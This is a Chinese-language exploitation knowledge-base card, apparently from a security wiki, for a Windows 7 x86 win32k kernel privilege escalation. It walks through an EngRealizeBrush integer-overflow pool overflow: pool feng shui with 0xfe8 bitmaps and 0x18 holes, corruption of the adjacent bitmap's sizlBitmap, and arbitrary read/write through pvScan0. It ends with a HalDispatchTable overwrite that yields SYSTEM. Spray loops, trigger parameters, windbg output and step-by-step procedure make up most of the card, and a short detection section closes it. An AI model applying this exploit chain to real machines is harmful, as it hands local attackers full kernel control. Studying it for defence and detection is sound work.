---
id: binary-pwn-kernel-win32k-0xfe8-0x18-page-tail-hole-fengshui-engbrush-field-sizlbitmap-expand
title: Win7 x86 池风水 0xfe8 位图页首 + 0x18 页尾洞：让漏洞的 0x10 分配（0x18 Gebr 块）落洞，EngRealizeBrush 结构体字段（可控到 +0x3C）跨页覆写下一页位图 SURFOBJ 把 sizlBitmap 扩大，GetBitmapBits 返回值 != 0xe88 定位受害位图
type: scenario
domain: binary
path: binary/pwn/kernel
technique: win32k-paged-session-pool-0xfe8-page-head-0x18-hole-engbrush-field-overflow-sizlbitmap-expand
tags:
- pwn
- kernel
- windows
- win32k
- gdi
- bitmap
- pool-feng-shui
- paged-session-pool
- sizlbitmap
- pool-overflow
- x86
- windows7
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1404
  verified_at: '2026-12-20T04:02:14+08:00'
  notes: 已对照原文及图片核对（0xfe8/0x18 池布局、EngRealizeBrush 字段写入、污染前后 dd、GetBitmapBits != 0xe88、fix header、HalDispatchTable+4 与 whoami）；修正 sizlBitmap 实为 cy 2→6（0x744×6=0x2B98，非 0x12AE8F/0x36D）及 fdad 地址笔误；未实测
url: /docs/binary/pwn/kernel/binary-pwn-kernel-win32k-0xfe8-0x18-page-tail-hole-fengshui-engbrush-field-sizlbitmap-expand/
draft: false
kb_aliases:
- 0xfe8 位图 0x18 洞
- 页尾 0x18 洞
- ENGBRUSH 字段溢出
- sizlBitmap 扩大
- 0x744 CreateBitmap
- RegisterClassEx 0x18 分配
- lpszMenuName TEST 0x18
- GetBitmapBits 0xe88
- corruptIndex
- bitmap fengshui
- 0x10 池大小回绕
---

## 一句话结论

Win7 x86 上，EngRealizeBrush 整数溢出触发的池越界写可用“0xfe8 位图块（池页首）+ 0x18 页尾空洞”的池风水落到相邻位图上：`CreateBitmap(0x744, 2, 1, 8, NULL)` 批量造 0xfe8 块（原文实测 size = (cx−0x100)*2+0x360 = 0xFE8，落在池页开头），`RegisterClassEx` 的类/菜单名（`lpszMenuName="TEST"`）批量造 0x18 对象并释放出页尾 0x18 洞；再把漏洞参数选成 `y*((x*0x20)>>3)+0x40+0x44 = 0x10`（x=0x12AE8F、y=0x36D）使 `PALLOCMEM(0x10,'rbeG')` 得到 0x18 块（0x10 数据 + 8 字节 x86 池头）填洞；随后 EngRealizeBrush 往 pengbrush 写结构体字段（`+0x14=cx_id`、`+0x18=cy_id` 可控，`+0x20=pengbrush+0x40`，`+0x3C=thereWillInit`，污染可控到 +0x3C），越过 0x18 块边界的 ENGBRUSH 字段先覆盖下一页页首位图块的池头与对象头（cx_id=0x12AE8F、cy_id=0x36D、cjScanPat=0x4ABA3C、pengbrush+0x40 落到 0xfdad5000–0xfdad5010），其中 +0x3C 处写入的值 6 落到该位图 SURFOBJ 的 `sizlBitmap.cy`（0xfdad502c），把 `sizlBitmap` 由 (0x744, 2) 改为 (0x744, 6)，读写量 0xE88 → 0x2B98；之后用 `GetBitmapBits(hBitmap[i], 0x1000, bits) != 0xe88` 定位被污染位图 `corruptIndex`，借其扩充后的 Set/GetBitmapBits 去改相邻位图的 `pvScan0`。

## 原理

- **为什么选 0x10 的分配**：漏洞池块大小 `poolsize = ((cx*0x20)>>3)*cy + 0x44 + 0x40 + 0x8(x86 池头)`。用 UINT 复算程序 `cal(x,y)=y*((x*0x20)>>3)+0x40+0x44` 令结果回绕成 0x10：取 cx=0x12AE8F、cy=0x36D → 0x10（`PALLOCMEM(ulSizeTotal+0x40)` 时 eax=0x10；`!pool` 显示新块 size 0x18、tag `Gebr : Gdi ENGBRUSH`）。选 0x10 的原因是污染字段只写到 pengbrush+0x3C，0x10 数据 + 8 池头的 0x18 块能让这些字段正好压到相邻位图 SURFOBJ 的字段上。
- **0xfe8 位图块（页首）**：`CreateBitmap(0x744, 2, 1, 8, NULL)` 在 Paged Session Pool 分配 0xfe8 块（原文 Win7 x86 公式 `size = (cx − 0x100)*2 + 0x360`，`? 2*(744-100)+0x360` → 0xFE8，windbg 数字为十六进制）；`!pool` 显示 `fdad5000 size: fe8 previous size: 0 (Allocated) Gh15`（previous size 0 = 页首块），其后恰好剩 0x18 到页尾（0x5000+0xfe8=0x5fe8，页止于 0x6000）。
- **0x18 洞（页尾）**：用 `RegisterClassEx` 循环批量分配 0x18 对象（原文代码：`WNDCLASSEX Class2 = {0}; wsprintf(st, "Class%d", s); Class2.lpfnWndProc = DefWindowProc; Class2.lpszClassName = st; Class2.lpszMenuName = "TEST"; Class2.cbSize = sizeof(WNDCLASSEX); if (!RegisterClassEx(&Class2)) break;`），原文亦提到 `lpszMenuName` 适合做该分配；释放出页尾 0x18 洞后，漏洞的 0x18 Gebr 块落入洞中（`*fdad5fe8 size: 18 previous size: fe8 (Allocated) *Gebr`）。
- **为什么这个布局成立（原文三条）**：① 0xfe8 大小的块会放在（池）页的开头（相邻块被释放时不会做 pool header 有无被破坏的检测）；② 0x18 会被内核漏洞点分配的 pool 填充；③ 漏洞的结构体属于 Paged Session Pool（池类型相同才能相邻）。
- **污染内容（可控到 +0x3C）**：EngRealizeBrush 往 pengbrush 写 `*(DWORD*)(pengbrush + 0x14) = cx_id; // 可控`、`*(DWORD*)(pengbrush + 0x18) = cy_id; // 可控`、`*(DWORD*)(pengbrush + 0x20) = pengbrush + 64;`、`*(DWORD*)(pengbrush + 0x3C) = thereWillInit;`。污染前后 `dd fdad4000+1000` 对比：受害位图 SURFOBJ 基址 0xfdad5018，原 `sizlBitmap`（0xfdad5028/0xfdad502c）为 `0x744 / 0x2`（8bpp，0x744×2 = 0xE88 字节的读写量；cjBits=0xe88 在 0xfdad5030，pvBits/pvScan0=0xfdad515c，lDelta=0x744）；触发后 0xfdad5000 起出现 `0012ae8f 0012ae8f 0000036d 004aba3c`（+0x10/+0x14=cx_id、+0x18=cy_id、+0x1C=cjScanPat=0x4ABA3C）与 `0xfdad5010=fdad5030`（+0x20=pengbrush+0x40）——ENGBRUSH 字段跨过 0x18 块边界先覆盖下一页页首位图块的池头（原 `47fd0000 35316847`='Gh15'）与对象头部；其中 +0x3C 处写入的值 6 落到 0xfdad502c，使 `sizlBitmap.cy` 由 `0x00000002` 变为 `0x00000006`（0xfdad5028 的 cx=0x00000744 不变）（pengbrush 起点 0xfdad4ff0，0x18 块在 0xfdad4fe8–0xfdad5000 即页尾，写入到 0xfdad502c 落进下一页 0xfdad5000 起的位图块）。
- **位图读写能力**：`GetBitmapBits/SetBitmapBits` 把 pvBits 拷到 `SURFOBJ.pvScan0` 指向处，能读写的大小由 `SIZEL sizlBitmap`（cx×cy）决定；原 cx=0x744、cy=2 → 0xE88 字节，cy 被改写为 6 后容量变为 0x744×6 = 0x2B98（原文 `? 744*2` = 0xe88、`? 744*6` = 0x2b98，说明读写量按 cx×cy 随 cy 增大）。借扩大后的读写，用 SetBitmapBits 覆盖相邻位图 SURFOBJ 的 `pvScan0` → manager/worker 任意读写（见关联 GDI 卡）。
- **定位被污染位图**：对至多 0x1000 个 CreateBitmap 位图逐个 `GetBitmapBits(hBitmap[i], 0x1000, bits)`：正常一律返回 0xe88，返回 != 0xe88 的那个即 `corruptIndex`（随后再打印 `GetBitmapBits(hBitmap[i], 0x2000, bits)` 的更大返回值）。
- **收尾（fix header）**：用扩充后的位图读回被破坏区域（`CopyMemory(corruptBuf, bits, 0xedc + 0x4)`；`corruptBuf+0xeac` 残留 manager 的 handle 备份，`*(DWORD32*)(corruptBuf+0xedc)=pWorkerPrvScan0` 后 `SetBitmapBits(hBitmap[corruptIndex], 0xedc+0x4, corruptBuf)`），再以 `fixPoolAddr = getGDIAddrByHandle(hManagerBitmap) − 0x1000` 算池头地址，`readOOB(fixPoolAddr+0x14, &fixHandle, 4)` 取回被覆盖的 handle，按 −0x8 / −0x4 / 0 / +0x4 / +0x8 把保存的数据写回（`writeOOB(...)`）修复堆头，避免后续释放蓝屏。
- **提权**：与原文系列第二篇相同，替换 `nt!HalDispatchTable` 指针——`halHooked = getHalDispatchoffSet4()`（原文输出 `[+] haldispatchtable offset 4 at: 83f3d3fc`、`[+] ntoskrnl.exe at kernel space: 83E12000`），`writeOOB(halHooked, &shellCode, sizeof(DWORD32))`，再 `NtQueryIntervalProfile(0x1234, &interVal)` 触发；验证截图中高权 cmd 的 `whoami` 变为 `nt authority\system`。

## 触发条件

- 与漏洞本体一致：Win7 x86、可调 GDI API、参数能令池大小回绕（本例 x=0x12AE8F、y=0x36D → 0x10）。
- Paged Session Pool 同池分配：`CreateBitmap` 位图块（0xfe8，Gh15）与 `RegisterClassEx`/菜单名对象（0x18）都在 Paged Session Pool；Win7 x86 为 8 字节池头（0xfe8+0x18 恰好填满 0x1000 页）。
- 触发时在 `CreatePatternBrush`/`DrawIconEx` 路径上命中 EngRealizeBrush（原调试在 `CreatePatternBrush` 后 `__debugbreak()` 断下即见污染）。
- 要读回/修复破坏区域需先拿到被扩大位图的读写（corruptIndex 位图）。

## 利用步骤

1. 复算并选定参数：`cal(x,y) = y*((x*0x20)>>3)+0x40+0x44` 在 UINT 下回绕为 0x10（0x12AE8F, 0x36D）。
2. 喷 0xfe8 位图块：`for (i=0;i<0x1000;i++) hBitmap[i] = CreateBitmap(0x744, 2, 1, 8, NULL);`
3. 造 0x18 对象：`for (s=0;s<2000;s++){ WNDCLASSEX Class2={0}; wsprintf(st,"Class%d",s); Class2.lpfnWndProc=DefWindowProc; Class2.lpszClassName=st; Class2.lpszMenuName="TEST"; Class2.cbSize=sizeof(WNDCLASSEX); if(!RegisterClassEx(&Class2)) break; }`
4. 按原文释放相邻的部分 0x18 对象造洞（原文未详述释放步骤，称留给后续风水文）：页内布局为 `0xfe8(bitmap alloc) + 0x18(free)`。
5. 触发（参数改为 0x12AE8F/0x36D 的 triggerTheVul）：`PALLOCMEM(0x10,'rbeG')` 的 0x18 块填洞；EngRealizeBrush 写字段到 +0x3C，覆写下一页位图 SURFOBJ 的 sizlBitmap。
6. 遍历 `GetBitmapBits(hBitmap[i], 0x1000, bits) != 0xe88` 找 `corruptIndex`；用该位图扩大后的 Set/GetBitmapBits 改相邻位图 `pvScan0` → manager/worker 任意读写。
7. `writeOOB(fixPoolAddr±...)` 修复池头/句柄（fix header）；`writeOOB(HalDispatchTable+4, &shellCode, 4)` + `NtQueryIntervalProfile(0x1234, &interVal)` 提权。

## PoC

```c
// 0xfe8 块喷溅（原文循环；Win7 x86 size = (cx-0x100)*2+0x360 = 0xFE8）
for (int i = 0; i < 0x1000; i++) hBitmap[i] = CreateBitmap(0x744, 2, 1, 8, NULL);
// 0x18 对象（原文循环）
for (int s = 0; s < 2000; s++) {
    WNDCLASSEX Class2 = { 0 };
    wsprintf(st, "Class%d", s);
    Class2.lpfnWndProc = DefWindowProc;
    Class2.lpszClassName = st;
    Class2.lpszMenuName = "TEST";
    Class2.cbSize = sizeof(WNDCLASSEX);
    if (!RegisterClassEx(&Class2)) break;
}
// 0x10 分配的验证（windbg）：
//   win32k!EngRealizeBrush+0x190: lea eax,[ebx+40h] ; eax = 00000010 -> call win32k!PALLOCMEM
//   !pool eax:
//     fdad5000 size: fe8 previous size: 0 (Allocated) Gh15
//     *fdad5fe8 size: 18 previous size: fe8 (Allocated) *Gebr
//     Pooltag Gebr : Gdi ENGBRUSH
// 定位被污染位图
for (int i = 0; i < 0x1000; i++) {
    if (GetBitmapBits(hBitmap[i], 0x1000, bits) != 0xe88) {
        corruptIndex = i;
    }
}
```

## 变体与关联

- 漏洞本体：[[binary-pwn-kernel-win32k-engrealizebrush-pattern-brush-integer-overflow-vsrccopys1d32-pool-oob]]
- 通用池风水与尺寸公式：[[binary-pwn-kernel-win32k-pool-fengshui-seven-step-0x200-hole-layout-rules]]（七步 0x200 洞布局/页分配方向）、[[binary-pwn-kernel-createbitmap-paged-session-pool-size-width-formula-deleteobject]]（Win8.1 x64 的 CreateBitmap 池公式，与本卡 Win7 x86 的 `(cx−0x100)*2+0x360` 常数不同）、[[binary-pwn-kernel-lpszmenuname-registerclass-pool-size-formula-tagwnd-tagcls-offset]]（菜单名对象池公式）。
- 同类“页尾溢出 → 扩大 sizlBitmap”：[[binary-pwn-kernel-ms16-098-cve-2016-3309-bfill-integer-overflow-pool-fengshui-bitmap-arbitrary-rw]]（bFill）、[[binary-pwn-kernel-cve-2016-0165-rgnmemobj-vcreate-integer-overflow-bitmap-lpe]]。
- 任意读写与提权：[[binary-pwn-kernel-gdi-bitmap-palette-pvscan0-arbitrary-rw]]、[[binary-pwn-kernel-hevd-arbitrary-write-win7-x64-haldispatchtable-shellcode]]、[[binary-pwn-kernel-haldispatchtable-kequeryintervalprofile-shellcode-return-restore]]。

## 检测与防御

- 补丁：win32k EngRealizeBrush 整数溢出的根因修复为根本；否则池风水仍可发生。
- 检测：进程批量创建宽度 ≥0x100 的 `CreateBitmap` + 批量 `RegisterClassEx` 后短时间内出现 `CreatePatternBrush`/`DrawIconEx`；`!pool` 中页首 `Gh15` 大块 + 页尾 `Gebr` 0x18 的固定组合；`GetBitmapBits` 返回值不等于预期 0xe88 的异常（循环探测位图）；大范围 `SetBitmapBits` 写。
- 防御：GDI 句柄配额、池隔离/随机化、内核池完整性检查；更新系统。
